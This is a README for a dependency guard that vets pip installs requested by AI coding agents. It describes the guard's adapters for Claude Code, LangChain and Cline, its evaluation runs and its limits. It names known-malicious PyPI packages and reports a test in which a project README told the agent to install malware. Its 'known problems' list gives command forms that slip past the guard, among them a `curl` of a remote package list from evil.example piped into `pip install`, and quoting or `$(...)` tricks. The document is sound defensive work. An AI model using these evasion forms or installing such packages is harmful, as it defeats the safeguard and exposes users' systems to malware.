# nlip-depsguard

A runtime dependency guard for AI coding agents, reached over NLIP (the Natural Language Interaction Protocol, Ecma standard ECMA-430). Before an agent runs `pip install X`, the guard checks X and everything X pulls in, and answers **allow**, **warn** or **block** with reasons. It catches package names a model invented, known-malicious packages, and known-vulnerable packages, whether it is the requested package or one of its dependencies. It also warns about a name that exists on PyPI but is one slip from the name of a very popular package. A slip is one letter added, dropped or changed, two neighbouring letters swapped, or a difference only in hyphens. A name that does not exist is blocked, and when it is one slip from a popular name the reason says which (`reqeusts`: "did you mean requests?"). The decision uses no language model, is cached, and fails closed: if the guard cannot find out, it does not say allow.

Entry for the NDSS SafeOSE '27 Open-Source AI Security Hackathon, Focus Area 3, "Security functions at unified control points" ([the hackathon page](https://safe-ose.github.io/hackathons.html#focus-detail-3)). We also propose a new countermeasure for ECMA-434, which has nothing on third-party components today: [docs/ECMA-434-proposal.md](docs/ECMA-434-proposal.md).

## See it work

The guard's answers to nine install requests. After `docker build -t nlip-depsguard .` ([Quick start](#quick-start)), this command runs the demo in the image. It reads package data from PyPI and installs nothing.

```
$ docker run --rm nlip-depsguard python scripts/demo_snapshot.py
asked about                answer  why
requests                   allow   no known advisories in the resolved closure
requests==2.19.0           block   requests==2.19.0 itself has 5 known advisories: PYSEC-2018-28, ...
                                   2 transitive dependencies carry known advisories: idna==2.7, urllib3==1.23
flask-superjson-utils-pro  block   not found in registry (possibly hallucinated, removed or mistyped)
reqeusts                   block   not found in registry (possibly hallucinated, removed or mistyped)
                                   did you mean requests?
tristanelbg==0.1.4         block   known malicious package: MAL-2024-6168 (matched in the malware feed by ...
htps1                      block   not found in registry (possibly hallucinated, removed or mistyped)
                                   the malware feed also lists this name (MAL-2024-5207), so it was ...
docker-compose==1.23.2     block   critical advisory in transitive dependency: PYSEC-2018-49 (pyyaml==3.13)
                                   closure may be incomplete: dependency metadata unavailable (no JSON ...
scrapy                     warn    scrapy==2.20.0 matches 1 older advisories only by extrapolation (this ...
pip install requests==2.19.0 tristanelbg==0.1.4
                           block   requests==2.19.0 itself has 5 known advisories: PYSEC-2018-28, ...
                                   2 transitive dependencies carry known advisories: idna==2.7, urllib3==1.23
                                   known malicious package: MAL-2024-6168 (matched in the malware feed by ...

decided from snapshot 8fd3fbe55c23; backend: snapshot+pypi-json
```

In the `.venv` of [Quick start](#quick-start), the same demo is `python scripts/demo_snapshot.py`.

To see the guard in front of Claude Code, you need Docker and an Anthropic API key. Put the key in `.env` (`cp .env.example .env`, then put the key after `ANTHROPIC_API_KEY=`) and run `make demo-claude`. In a container, it starts the guard and Claude Code 2.1.318 with the hook in its settings, and opens a Claude Code session in which you ask it to install packages. `make demo-claude-check` runs four of the installs above instead (`requests==2.19.0`, `reqeusts`, `tristanelbg==0.1.4` and `requests`), with nobody asked, and prints what the guard decided and what pip installed. Nothing is installed on your machine, and your own Claude Code is not touched. The key never goes into an image, and the commands the agent runs do not get it in their environment: [docs/claude-code.md](docs/claude-code.md), "The demo, in a container".

`make demo-langchain` does the same for the decorator, with the same `.env`. In a container, it starts the guard and an agent built with LangChain whose install tool is wrapped by `guarded_tool`, and gives you a prompt. Each install prints what the agent asked for, the guard's decision and its first reason, and whether pip ran. The model is Claude Haiku 5.5 unless `MODEL` names another (`make demo-langchain MODEL=...`). `python scripts/demo_langchain.py --dry-run` in that image calls no model: it asks the install tool for `adcandy`, a release the malware feed lists, and checks that pip did not run (`tests/test_demo_langchain.py`).

`make demo-cline` does the same in Cline, with the same `.env`. In a container, it starts the guard, sets up the Cline CLI 3.0.77 with the hook of the runs in Cline ([evaluation/cline_experiment/](evaluation/cline_experiment/README.md)), and opens a shell in a project folder. In that shell, `cline` opens Cline's terminal interface and `cline "a request"` sends one request. Cline approves its own tool calls, so the guard is the only check. `decisions` lists the guard's decisions, and `exit` ends the demo. `make demo-cline ASK="a request"` sends one request without a shell.

Without an API key, a recorded run shows the same end to end. [evaluation/results/claude_code_haiku_2026-11-16/runs/a01-readme-malware/guard/rep-1/attempt-1/](evaluation/results/claude_code_haiku_2026-11-16/runs/a01-readme-malware/guard/rep-1/attempt-1/) holds a Claude Code session with Claude Haiku 5.5 in which the project's README asked for `pip install adcandy`. The model issued that command, the hook asked the guard, and the guard blocked it as known malware (MAL-2023-2477). `transcript.jsonl` holds the session, and `audit.jsonl` the guard's decision. The report's 630 recorded runs are in the four `claude_code_*` and `langchain_*` folders of [evaluation/results/](evaluation/results/).

## Where it sits

<p align="center"><img src="docs/figures/architecture.png" alt="Claude Code reaches the guard through a hook, and LangChain or Agno agents through the decorator; both adapters ask the guard over NLIP" width="700"></p>

nlip-depsguard is one security function at the tool boundary, where an agent calls outside tools and models. In the hackathon page's terms it is a Type-3 security extension. It has two parts. The guard decides. The adapter, at the tool boundary, asks the guard before each install and carries out its answer. There are two adapters, and the hook does not use the decorator:

- `guarded_tool` ([nlip_depsguard/agents.py](nlip_depsguard/agents.py)), a Python decorator for an agent whose install tool is a Python function. With its default settings the tool runs on allow only. A warn needs a person's decision and the decorator has nobody to ask, so on warn the tool does not run. With `block_on=("block",)`, the tool also runs on a warn about a package the guard vetted. The tool does not run on block, or when the guard cannot be reached or gives no answer it can act on.
- `claude_code_hook.py` ([docs/claude-code.md](docs/claude-code.md)), a hook that Claude Code runs before every shell command. On block the command does not run. On warn the person is asked. In `bypassPermissions`, `dontAsk` or `plan` mode a question may reach nobody. In those modes, and in a mode the hook does not know, the command is refused with the reasons. `NLIP_GUARD_HOOK_WARN=deny` refuses it in every mode. On allow, Claude Code's own permission rules decide as before. When the guard cannot be asked, a command that looks like an install does not run, and other commands do.

Claude Code gets a hook, not the decorator, because it has no install function to wrap: the model installs by typing shell commands into Claude Code's built-in shell tool. A hook sees every such command before it runs, without any change to Claude Code. It sends the whole command line, and the guard finds the installs in it.

The decision uses the message, local state (the cache and the two pinned data files: the advisory snapshot and the list of popular names) and the policy (`guard.Policy`). One input is outside that list: package metadata (which versions exist and what they require) is read from the registry when the decision is made. The tests take it from recorded registry answers or from a fake registry, and `evaluation/reproduce.py` from recorded answers. In the four dated runs with a real model and in the demos, it is read from PyPI. Whether that fits the hackathon's rule is a question for the organizers; see [docs/nlip-interface.md](docs/nlip-interface.md).

## Quick start

With Docker, nothing depends on the machine you run it on: the container brings its own Python (3.13), and `constraints.txt` fixes the version of every package.

```
docker build -t nlip-depsguard .
docker run --rm --network none nlip-depsguard      # about three minutes, no network: every committed result must come out again, then the tests
```

It ends with `reproduced: every committed result comes out again` and exit status 0. `make docker` runs both commands. The build needs the network once, to install the packages; the run needs none, and `--network none` shows that nothing is fetched. A few tests need a tool the image does not have (`make`, a second Python, LangChain, and for one test of the demo the `claude` command), and a few read the records or the scripts of the runs with a real model, which the image leaves out. These tests are skipped there.

Without Docker, in a virtual environment with Python 3.10 or newer:

```
python3 -m venv .venv
. .venv/bin/activate
pip install -c constraints.txt -r requirements.txt -r requirements-validate.txt pytest
python evaluation/reproduce.py --tests        # every committed result must come out again, then the whole test suite
```

`make reproduce` does the same in one command. `make reproduce-uv` does it with a Python 3.13 that [uv](https://docs.astral.sh/uv/) fetches itself, so the machine needs no Python at all.

`reproduce.py` replays 5,648 recorded decisions from recorded registry answers and the pinned advisory snapshot. It exits with status 0 only if each of eight checks gives exactly what is committed (decisions, install-command forms, registry outage, package identifiers and bills of materials, the documentation's example messages, the simulated time saved by fetching dependencies side by side, the look-alike measurements, summary tables). With `--tests` it then runs the test suite. The packages of `requirements-validate.txt`, installed in the image and by each set-up above, let `reproduce.py` also check the bills of materials against the official CycloneDX JSON schemas and the identifiers against the reference Package-URL parser. Without them those two checks are skipped.

### The plugin, for the Claude Code you use every day

The simplest way to put the guard in front of the Claude Code you use every day is the plugin in [claude-code-plugin/](claude-code-plugin/README.md). It works in the terminal, in the VS Code extension and in the desktop app, and one command installs it. When a session starts, the plugin starts its own guard on your machine, and it counts what the guard checked in each session. Unlike the service below, it takes live advisory data from deps.dev and OSV by default. It stands apart from the code that the report evaluated: it carries its own copy of the guard and of the hook, so `nlip_depsguard/` does not change for it. [claude-code-plugin/README.md](claude-code-plugin/README.md) says how to install, use, pause and remove it.

### Run the service on your machine

The guard can also run on the machine itself, for example in front of the Claude Code you use every day. To run the service and to put the guard in front of Claude Code, in the activated `.venv` (`make serve` and `make hook` do the same):

```
uvicorn nlip_depsguard.guard_server:app --port 8765                                 # the NLIP service; it decides from the pinned advisory snapshot
python3 -I nlip_depsguard/claude_code_hook.py --print-settings                      # the entry that puts the guard in front of Claude Code's shell
```

The pinned snapshot is the default source of advisories. `NLIP_GUARD_BACKEND` chooses the source by name: `snapshot` (the default, also when unset), `pypi` or `depsdev`. Any other value stops the service at start-up, so that a misspelt name cannot quietly pick another source ([docs/nlip-interface.md](docs/nlip-interface.md), section 2).

To put the guard in front of Claude Code, merge the printed entry into `~/.claude/settings.json` and run `python3 -I nlip_depsguard/claude_code_hook.py --check` ([docs/claude-code.md](docs/claude-code.md)). The one test that runs the real `claude` command (in `tests/test_demo_claude_code.py`) is skipped where that command is not installed. The demo's image, `Dockerfile.claude-code`, has it.

`make serve` keeps a hash-chained record of every decision in `~/.local/state/nlip-depsguard/audit.jsonl`, outside the repository. When `$XDG_STATE_HOME` is set to an absolute path, the record is kept under `$XDG_STATE_HOME/nlip-depsguard/` instead. `make serve NLIP_GUARD_AUDIT=` keeps none. The `uvicorn` command above keeps one only when given `NLIP_GUARD_AUDIT=audit.jsonl`. `python -m nlip_depsguard.auditlog verify ~/.local/state/nlip-depsguard/audit.jsonl` checks that nobody changed the record (details: [docs/nlip-interface.md](docs/nlip-interface.md), section 8).

The service answers callers on the same machine only, unless it is given access tokens (`NLIP_GUARD_TOKENS_FILE`). For other machines, give it tokens and serve it over TLS (`uvicorn ... --ssl-keyfile guard.key --ssl-certfile guard.crt`); the clients take `NLIP_GUARD_TOKEN` and `NLIP_GUARD_CA_FILE`. The service limits the size of a message, the number of install requests in one message, the time one decision may take, and how often a caller may ask ([section 2](docs/nlip-interface.md) says how, and [section 7](docs/nlip-interface.md) lists the limits).

To ask the running service about a package, send an NLIP message to `POST http://127.0.0.1:8765/nlip/`. The exact messages are in [docs/nlip-interface.md](docs/nlip-interface.md); from Python:

```python
from nlip_depsguard.nlip_clients import NLIPClient
verdict, bom = NLIPClient("http://127.0.0.1:8765").vet_with_bom("pypi", "requests", "2.19.0")
print(verdict["decision"], verdict["reasons"])      # block [...]; bom is a CycloneDX document
```

### The decorator in your own agent

`guarded_tool` imports no agent framework. It wraps a plain Python function that takes `(ecosystem, name, version)`: it asks the guard over NLIP and calls the function on allow only; otherwise it raises `ToolBlocked`, which carries the guard's answer. Only the few lines that hand the function to the model as a tool belong to the framework. The pattern:

```python
from nlip_depsguard.agents import guarded_tool, ToolBlocked

safe_install = guarded_tool("http://127.0.0.1:8765")(pip_install)    # pip_install(ecosystem, name, version): your install code

def install_for_model(name: str, version: str = "") -> str:
    try:
        safe_install("pypi", name, version or None)
        return f"installed {name}"
    except ToolBlocked as e:                     # the model reads why, and can tell the user
        return f"Not installed: the dependency guard did not allow it.\n{e}"
```

Then register `install_for_model` as a tool, as the framework does it:

```python
# LangChain
@tool
def install_package(name: str, version: str = "") -> str:
    """Install a Python package from PyPI."""
    return install_for_model(name, version)

# CrewAI
@tool("install_package")
def install_package(name: str, version: str = "") -> str:
    """Install a Python package from PyPI."""
    return install_for_model(name, version)

# Langroid
class InstallPackage(lr.agent.ToolMessage):
    request: str = "install_package"
    purpose: str = "Install the Python package <name>, at <version> if given."
    name: str
    version: str = ""
    def handle(self) -> str:
        return install_for_model(self.name, self.version)

# Agno: a plain function is a tool (examples/agno_install.py)
agent = Agent(model=Claude(id="claude-haiku-5-5"), tools=[install_for_model])
```

The decorator has been run in its own tests (`test_agents.py`), in a LangChain agent in 126 of the 252 runs of [evaluation/langchain_experiment/](evaluation/langchain_experiment/README.md) (63 with Claude Haiku 5.5 and 63 with Claude Opus 5.5; the other 126 had no guard), and in `make demo-langchain`. `examples/agno_install.py` was run in the project's container with agno 3.2.1 and Claude Haiku 5.5: a request to install `requests` 2.19.0 was blocked, and one to install `requests` was allowed. `Dockerfile.agno` builds the project's image with `requirements-agno.txt` added. The guard runs in the same container as the example, and the key comes from `.env`, mounted read only. To run the example yourself in a container of that image:

```
make demo-agno                              # one request: install requests 2.19.0, which the guard blocks
make demo-agno ASK="install requests"       # another request
```

or in your own environment, after `make reproduce` (which makes `.venv`):

```
make serve                                                     # terminal 1: the guard
.venv/bin/pip install -r requirements-agno.txt                 # terminal 2
ANTHROPIC_API_KEY=... .venv/bin/python examples/agno_install.py "install requests version 2.19.0"
```

The example takes the key from the environment, so pip, which its tool runs, gets it too: use a key made for trying this, with a low spending limit. The CrewAI and Langroid lines have not been run; they follow each framework's usual way of adding a tool, which can change between versions.

The guard sees only the installs that go through the wrapped function. An agent that also has a shell or a tool that runs code can run pip there, unseen. So give the agent no other way to install, or check that tool's commands too, as the Claude Code hook does for its shell.

## What was measured

Everything below is replayed offline by `reproduce.py`, except where a row says otherwise. The test sets are ours (built from pinned public data and a fixed seed), so the numbers show that the mechanism works, not how it performs in the field. [evaluation/README.md](evaluation/README.md) and [evaluation/results/summary.md](evaluation/results/summary.md) give the method, the baselines and the confidence intervals.

| Question | Result |
|---|---|
| Invented or mistyped names (200) | all 200 blocked |
| Known-malicious packages and releases (300: 200 releases, 100 whole packages) | all 300 blocked, also when a simulated registry still lists them as clean (a plain existence check: 0 of 300 then) |
| Newest release of 300 popular projects | 299 allow, 1 warn, 0 block |
| Old pins of 300 popular projects | 207 allow, 17 warn, 76 block (checking only the requested package would miss 20 of the 93 alerts) |
| Dependency closures against `uv` as an independent resolver | 300 of 300 identical (newest releases); 243 of 248 (old pins), the other 5 are flagged "may be incomplete" |
| 394 install-command forms an agent might write | all 394 read as expected, none passes unnoticed. The table and the code that reads install commands grew together, so this shows that the forms we thought of are read, not how many others are |
| Registry unreachable (1, 5, 20, 100 % of requests dropped) | fail-closed: no decision became weaker; with fail-closed turned off (`Policy.fail_closed`), 3, 38, 88 and 273 did (of 1,100 decisions) |
| A registry that did not answer, in the runs with a real model (a live event on 16 November 2026, not replayed) | once in the 991 decisions of the four runs, the attempts that were run again included: PyPI did not answer in time, and the guard answered block after 31.9 s, as its fail-closed rule says. It was in a run without the guard, where the answer was only recorded ([a08-requirements-malware/none/rep-3](evaluation/results/claude_code_haiku_2026-11-16/runs/a08-requirements-malware/none/rep-3/attempt-1/audit.jsonl)) |
| Registered names one slip from a very popular one: a warning, never a block | 5.8% of the 11,950 names the pinned malware feed lists are one slip from a top-1,000 name, against 0.5% of 5,000 legitimate projects held out of the list (12.1 times as often); of the 916,870 other names PyPI has registered, 1,724 (1 in 532) are flagged (a live count, not replayed). [evaluation/README.md](evaluation/README.md) |
| Time per decision, live registry, no cache (measured on 4 November 2026 from a datacenter network, not replayed) | median 44 ms for a single package, 0.9 s for 16 or more (the guard fetches dependencies side by side; in a simulation with 50 ms per request, the median for 16 or more packages fell from 2.4 s to 1.15 s); replayed from disk 0 to 2 ms |

## Reproducing the paper's results

The report's numbers come from four recorded runs, not from the replay above: Claude Code with Claude Haiku 5.5 in 189 runs, 63 of them with the guard's hook, Claude Code with Claude Opus 5.5 in 189 runs, 63 of them with the guard's hook, a LangChain agent with Claude Haiku 5.5 in 126 runs, 63 of them with the decorator, and the same agent with Claude Opus 5.5 in 126 runs, 63 of them with the decorator. The other runs had no guard, and in Claude Code half of them ran in auto mode. The records in [evaluation/results/](evaluation/results/) hold every run's transcript, the guard's audit log and the hashes of the code that ran. The command below rebuilds each run's `analysis.json`, the source of most of the report's numbers, from those records, and compares it byte for byte with the committed file. It needs no API key and no network, and uses the image that `make docker` builds. The guard's decision times and what the final replies say come from the audit logs and the transcripts.

```sh
docker run --rm --network none -v "$PWD":/app:ro -w /app nlip-depsguard sh -c '
python -B evaluation/claude_code_experiment/summarize.py evaluation/results/claude_code_haiku_2026-11-16 /app --json /tmp/hook.json &&
cmp /tmp/hook.json evaluation/results/claude_code_haiku_2026-11-16/analysis.json &&
python -B evaluation/claude_code_experiment/summarize.py evaluation/results/claude_code_opus_2026-11-22 /app --json /tmp/opus.json &&
cmp /tmp/opus.json evaluation/results/claude_code_opus_2026-11-22/analysis.json &&
python -B evaluation/langchain_experiment/summarize.py evaluation/results/langchain_haiku_2026-11-17 /app --json /tmp/decorator.json &&
cmp /tmp/decorator.json evaluation/results/langchain_haiku_2026-11-17/analysis.json &&
python -B evaluation/langchain_experiment/summarize.py evaluation/results/langchain_opus_2026-11-25 /app --json /tmp/decorator-opus.json &&
cmp /tmp/decorator-opus.json evaluation/results/langchain_opus_2026-11-25/analysis.json &&
echo "all four analyses rebuilt, identical to the committed analysis.json files"'
```

A later run, which the report does not give, put the guard in front of a third agent: the Cline CLI 3.0.77 with Claude Haiku 5.5, in 126 runs, 63 of them with the guard ([evaluation/cline_experiment/](evaluation/cline_experiment/README.md)). Its adapter, a Cline hook, runs the project's Claude Code hook unchanged. The same kind of command rebuilds its analysis:

```sh
docker run --rm --network none -v "$PWD":/app:ro -w /app nlip-depsguard sh -c '
python -B evaluation/cline_experiment/summarize_cline.py evaluation/results/cline_haiku_2026-12-17 /app --json /tmp/cline.json &&
cmp /tmp/cline.json evaluation/results/cline_haiku_2026-12-17/analysis.json &&
echo "the analysis of the run in Cline rebuilt, identical to the committed analysis.json"'
```

To run the experiments again, with Docker and an Anthropic API key, follow "How to run it" in [evaluation/claude_code_experiment/README.md](evaluation/claude_code_experiment/README.md), [evaluation/langchain_experiment/README.md](evaluation/langchain_experiment/README.md) and [evaluation/cline_experiment/README.md](evaluation/cline_experiment/README.md). A new run is a new sample: the model and PyPI can answer differently, so its counts can differ from the report's.

## Standards

| Standard | Use here |
|---|---|
| ECMA-430 NLIP, ECMA-431 HTTP binding | the guard is an NLIP service: a text message plus labelled JSON parts in, a text summary plus `verdict` (and optionally `cyclonedx`) parts out. [docs/nlip-interface.md](docs/nlip-interface.md) |
| ECMA-434 security profiles | proposed new entry 7.3.4 Third-Party Component Vetting, with assertions a test can check ([docs/ECMA-434-proposal.md](docs/ECMA-434-proposal.md)). The guard is itself an NLIP agent: how it follows 7.1.1, 7.1.2, 7.2.1, 7.2.4 and 7.2.5 is in section 2 of [docs/nlip-interface.md](docs/nlip-interface.md) |
| ECMA-427 Package-URL | every package in a verdict is named by its Package-URL, for example `pkg:pypi/requests@2.19.0`, except a conda package and an install whose packages cannot be read (their `purl` is null) |
| ECMA-424 CycloneDX | on request, a bill of materials (version 1.7, or 1.6) of the vetted closure: dependency edges, advisories, the decision and the data version behind it |

## Where things are

| Path | What |
|---|---|
| `nlip_depsguard/guard.py` | the decision engine: dependency resolver, advisory lookup, policy, install-command reader |
| `nlip_depsguard/guard_server.py` | the NLIP service (`nlip_server` 0.1.3, unmodified) |
| `nlip_depsguard/access.py` | its front door: access tokens, local callers only without them, limits on message size and on how often a caller may ask |
| `nlip_depsguard/lookalike.py`, `snapshot_data/popular_pypi.json.gz` | the look-alike rule's question ("is this name one slip from a very popular one?") and its pinned list: the 15,000 most downloaded PyPI projects, names only (0.1 MB); `python -m nlip_depsguard.lookalike reproduce` rebuilds the list from its source (needs network) |
| `nlip_depsguard/sbom.py` | Package-URLs and the CycloneDX document |
| `nlip_depsguard/auditlog.py` | the audit log: one hash-chained, optionally signed line per decision, and the command that verifies it |
| `nlip_depsguard/snapshot.py`, `snapshot_data/` | the pinned advisory snapshot (0.9 MB) and the code that builds, verifies and reads it; `python -m nlip_depsguard.snapshot reproduce` (needs `requirements-build.txt` and network) rebuilds it from the three source repositories at their pinned commits |
| `nlip_depsguard/agents.py`, `nlip_depsguard/nlip_clients.py` | the adapter `guarded_tool`, and small NLIP HTTP clients. `agents.py` also holds `EgressGuardMixin`, an optional check of an agent's outgoing messages. It cuts out each install command the guard did not let through, and has unit tests but no results in `evaluation/`. It is not part of our hackathon entry, which is one check at one place, the tool boundary |
| `nlip_depsguard/claude_code_hook.py` | the adapter for Claude Code: a `PreToolUse` hook in one file, standard library only, that fails closed; `--print-settings` and `--check`. [docs/claude-code.md](docs/claude-code.md) |
| `claude-code-plugin/`, `.claude-plugin/marketplace.json` | the plugin for everyday use in Claude Code (the terminal, VS Code and the desktop app): its own copy of the guard and of the hook, its tests and its hand check. The marketplace file lets Claude Code install it from this repository. [claude-code-plugin/README.md](claude-code-plugin/README.md) |
| `nlip_depsguard/replay.py`, `fixtures/live/` | recording and replay of registry answers; the answers recorded from the real deps.dev, OSV and PyPI services on 4 November 2026 |
| `evaluation/` | the evaluation: test sets, recordings, scripts, committed results, `reproduce.py`, and the scripts of the runs with a real model (`claude_code_experiment/`, `langchain_experiment/`, `cline_experiment/`) with their records (`results/claude_code_*/`, `results/langchain_*/`, `results/cline_*/`) |
| `docs/` | the two standards documents, the page on Claude Code, the outcome of every run with a real model, task by task (`docs/per-task-results.md`, which `docs/make_per_task_results.py` makes from the five `analysis.json` files), the figure above (`docs/figures/`) and the example NLIP messages, which `docs/make_examples.py` makes from the real code |
| `scripts/live_check.py`, `scripts/demo_snapshot.py` | live comparison of the three backends (`snapshot`, `pypi`, `depsdev`), and the demo above |
| `scripts/demo_claude_code.py`, `.env.example` | the live demo in Claude Code (`make demo-claude`, `make demo-claude-check`): the guard and Claude Code in one container, the key read from `.env`. [docs/claude-code.md](docs/claude-code.md) |
| `scripts/demo_langchain.py` | the live demo of the decorator (`make demo-langchain`): the guard and a LangChain agent whose install tool is wrapped by `guarded_tool`, in the image of `Dockerfile.langchain` |
| `scripts/demo_cline.py` | the live demo in Cline (`make demo-cline`): the guard and the Cline CLI 3.0.77 in a container, with the hook of the runs in Cline |
| `examples/`, `Dockerfile.agno`, `requirements-agno.txt` | a minimal Agno agent with the decorator around its install tool, and its container (`make demo-agno`; "The decorator in your own agent", above) |
| `tests/` | the tests; `python -m pytest -q` runs them offline (`pytest.ini` points it there). `test_nlip_facts.py` checks what the code relies on in `nlip_sdk` and `nlip_server` |
| `Dockerfile`, `Dockerfile.claude-code`, `Makefile`, `requirements*.txt`, `constraints.txt` | the container (`make docker`), and the same with Claude Code 2.1.318 added, for the live demo (`make demo-claude`, `make demo-claude-check`); `make reproduce` and `make reproduce-uv` (set up an environment and replay everything), `make test`, `make serve`, `make hook`; the requirements to run, to validate the standards output with the official checkers, and to rebuild the snapshot; the exact version of every package of the image (`constraints.txt`, which `make constraints` pins again). `requirements-langchain.txt` with `constraints-langchain.txt`, and `requirements-agno.txt`, add the agent frameworks of `Dockerfile.langchain` and `Dockerfile.agno` |

## What it does not do

- It finds known problems and one kind of suspicious name. A package that no advisory covers and no malware feed lists is allowed, unless its name is one slip from one of the 1,000 most downloaded projects, which is a warning. In a live run on 4 November 2026, with the guard of that date, 19 of the 42 registered look-alikes in our name pool were allowed (23 without that rule): the rule cannot see a slip of a name shorter than 6 characters (`numpy`, `flask`), or a plausible made-up name (`requests-client`). The name pool is 849 names made up by fixed rules, 42 of which were registered on PyPI on 4 November 2026 (`evaluation/sets/made_up_pool.json`).
- It does not read package contents, check hashes, or run anything. It does not read lock files or manifests either: an install from them (`uv sync`, `npm ci`, `pip install -r requirements.txt`) is answered warn, because the guard cannot see what they list.
- The advisory data is frozen at the snapshot date: an advisory published later is unknown to the guard until the snapshot is rebuilt.
- Measured end to end for PyPI only. With the default `snapshot` backend, the guard vets PyPI packages only, and answers warn for an npm, cargo, Go or conda package ("ecosystem ... is not supported"). The `depsdev` backend also vets npm, through deps.dev and OSV, and has five recorded live cases and one recorded malicious npm release. No backend vets cargo, Go or conda packages, although their install commands are read.
- Old releases that publish no machine-readable dependency list leave the closure incomplete, and so does a version conflict that the resolver cannot settle, because it does not backtrack. In both cases the guard reports that the closure may be incomplete and answers at least warn.
- It works out every dependency tree for one fixed environment, Python 3.12 on Linux x86_64 (`PY_ENV` in `nlip_depsguard/guard.py`), so that the answer does not depend on the machine the guard runs on. A dependency that only another platform or Python version pulls in is not followed, so it is not vetted. For an install with no version, the `snapshot` and `pypi` backends vet the newest release that installs on Python 3.12; on another Python an installer may pick another one (`guarded_tool` pins the install to the release vetted; the hook does not change the command).
- The guard reads one command at a time, and only its text. A script the agent writes and then runs (`bash setup.sh`) is not looked into. An index set by an earlier command (an exported `PIP_INDEX_URL`) or written into a configuration file by other means is not seen. A command the guard does not take for an install (`gem install`, `apt-get install`, `brew install`), or one whose installer or verb is only a shell variable (`p=pip; $p install x`, `pip $VERB x`), is not vetted: the guard answers that it found no install in it, so in Claude Code it runs. Text that only mentions an install can still be read as one, a false alarm: in `echo "pip install README.md" > notes.txt`, which only writes a note, the guard finds an install of a package named `README.md`. How often such false alarms happen in real sessions was not measured.
- Claude Code was tried in version 2.1.318, in the demo's container (Linux on arm64): with Claude Haiku 5.5 in the demo on 14 and 15 November 2026 ([docs/claude-code.md](docs/claude-code.md)) and in 189 runs on 16 November 2026, and with Claude Opus 5.5 in 189 runs on 22 November 2026 ([evaluation/claude_code_experiment/](evaluation/claude_code_experiment/README.md)). The setting `onFailure` in the printed entry, which stops the command when the hook fails or takes too long, needs Claude Code 2.1.295 or later. The question to the person in a terminal session was not tried by hand.
- The decorator sees only the tool it wraps: an agent that starts pip another way (from Python, through a shell) passes it unseen. In the two LangChain runs, with Claude Haiku 5.5 and with Claude Opus 5.5, no install did so, but each prompt told the model to install with `install_package` ([evaluation/langchain_experiment/tasks.json](evaluation/langchain_experiment/tasks.json)), so the runs do not show how often an agent goes around the tool.
- Access control is simple: static bearer tokens read from a file, TLS served by uvicorn, a per-caller rate limit that lives in one process. No expiry or scopes for tokens, no OAuth.
- The audit log shows that a record was changed; it does not stop anyone from changing it (the last lines can be cut off unnoticed unless you noted the head elsewhere, and whoever holds the key can rewrite everything).
- **Known problems in the command reader, not yet fixed:**
  - An install inside a quoted string, with a quoted argument of its own, loses the packages after that argument. In `bash -c 'pip install "clean" badlib==1.0'` only `clean` is vetted, so the command is allowed.
  - An install inside `$(...)` or backticks, among the arguments of another install, is not vetted. `pip install clean==1.0 $(pip install badlib==1.0)` gets a warn (the person is asked) instead of a block.
  - When two installs in one command have the same text, the guard keeps only the first. In `cat reqs.txt | xargs pip install; curl -s https://evil.example/l.txt | xargs pip install`, the second, a list fetched from a remote address, is dropped. On its own it gets a block; here the answer is a warn.
  - The hook's own check, which decides when the guard cannot be asked, misses some forms that the guard reads, such as `$(which npm) x evilpkg`. A command longer than the guard's message limit (256 KiB) is judged by that check alone, so such a command can run without a check.
  - The word `yarn` anywhere is read as an install from the project's lock file, so `which yarn` or `brew install yarn` gets a warn: a false alarm.
  - `PIP_PRE` or `UV_PRERELEASE`, set for one command, is applied to every install by that installer in the text, so the guard can vet a pre-release that pip does not install.

## Data and credits

The advisory snapshot is a trimmed copy of the PyPA Advisory Database and the GitHub Advisory Database (both [CC BY 4.0](https://creativecommons.org/licenses/by/4.0/)) and OpenSSF Malicious Packages ([Apache 2.0](LICENSES/Apache-2.0.txt)), at pinned commits; the list of popular names is the ranking of [hugovk/top-pypi-packages](https://github.com/hugovk/top-pypi-packages) at a pinned commit, names and order only; credit and details are in [snapshot_data/ATTRIBUTION.md](snapshot_data/ATTRIBUTION.md). Package metadata comes from PyPI; [fixtures/live/](fixtures/live/) also holds answers of deps.dev and OSV. The recordings in [evaluation/recordings/](evaluation/recordings/) and `fixtures/live/` are cut down to the fields the guard reads, plus a few small fields of PyPI's answers that it does not read, such as the upload time of each file (`replay.py` lists the PyPI fields it keeps).

Licence: MIT, see [LICENSE](LICENSE). It covers the code and our own text. The data files (the advisory snapshot, the list of popular names, the recorded registry answers) keep the licences of their sources, named above.
